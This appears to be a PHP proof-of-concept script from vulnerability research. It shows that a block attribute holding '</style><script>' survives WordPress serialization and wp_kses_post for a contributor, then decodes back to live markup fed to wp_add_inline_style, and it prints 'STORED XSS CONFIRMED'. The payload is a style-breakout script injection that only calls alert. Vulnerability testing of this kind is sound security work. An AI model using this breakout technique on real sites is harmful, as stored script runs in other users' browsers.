<?php
// Faithful test: attacker types real </style><script> as the block attribute value in the editor.
// Core serialize_block_attributes() escapes < > & to \u00XX exactly like the block editor's JS.
$typed = '</style><script>alert(String.fromCharCode(82,84,95,75,83,69,83))</script>';
$attrs = array('id' => 'sbx2', 'sbStyle' => $typed);
$ser = serialize_block_attributes($attrs);      // WP core: this is what gets stored in post_content
$content = '<!-- wp:paragraph ' . $ser . " -->\n<p>hi</p>\n<!-- /wp:paragraph -->";

echo "== serialize_block_attributes output (as the editor stores it) ==\n$ser\n\n";
$hasRealLt = (strpos($ser, chr(60).'script') !== false);          // chr(60) = '<'
echo "serialized contains a REAL '<script' :  " . ($hasRealLt ? "YES" : "NO (escaped to backslash-u003c)") . "\n\n";

// Contributor save => wp_kses_post applied (no unfiltered_html)
$after = wp_kses_post($content);
echo "== after wp_kses_post (contributor) ==\n$after\n\n";
$survives = (strpos($after, 'u003cscript') !== false);
echo "escaped payload SURVIVES kses (still in stored content): " . ($survives ? "YES" : "NO") . "\n\n";

// Render: parse_blocks json-decodes attributes back to real characters
$blocks = parse_blocks($after);
$attr = isset($blocks[0]['attrs']['sbStyle']) ? $blocks[0]['attrs']['sbStyle'] : '(none)';
echo "== parse_blocks attrs['sbStyle'] (value fed to wp_add_inline_style) ==\n$attr\n\n";
$breakout = (strpos($attr, chr(60).'/style'.chr(62).chr(60).'script') !== false); // <\/style><script
echo "decoded back to REAL </style><script> at render: " . ($breakout ? "YES  => STORED XSS CONFIRMED" : "NO") . "\n";
